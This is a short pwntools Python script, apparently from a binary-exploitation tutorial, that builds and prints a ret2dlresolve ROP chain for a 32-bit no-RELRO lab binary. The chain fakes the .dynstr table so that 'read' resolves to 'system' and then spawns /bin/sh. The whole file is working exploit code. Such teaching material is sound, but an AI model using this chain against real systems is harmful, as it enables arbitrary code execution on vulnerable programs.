#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""打印图 16 的 ret2dlresolve ROP 链（从返回地址 0x70 开始）。"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='error')

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BIN = os.path.join(ROOT, 'advanced', 'main_no_relro_32')

elf = ELF(BIN)
rop = ROP(elf)

rop.raw(b'a' * 112)                    # padding 到返回地址
rop.read(0, 0x08049808, 4)             # DT_STRTAB.d_ptr -> fake dynstr
dynstr = elf.get_section_by_name('.dynstr').data().replace(b'read', b'system')
rop.read(0, 0x080498e0, len(dynstr))   # fake dynstr
rop.read(0, 0x080499e0, 8)             # "/bin/sh\0"
rop.raw(0x08048376)                    # read@plt+6: push 8; jmp PLT0
rop.raw(0xdeadbeef)                    # system 假返回地址
rop.raw(0x080499e0)                    # system 参数

dump = rop.dump().splitlines()
start = next(i for i, line in enumerate(dump) if line.startswith('0x0070:'))
print('\n'.join(dump[start:]))
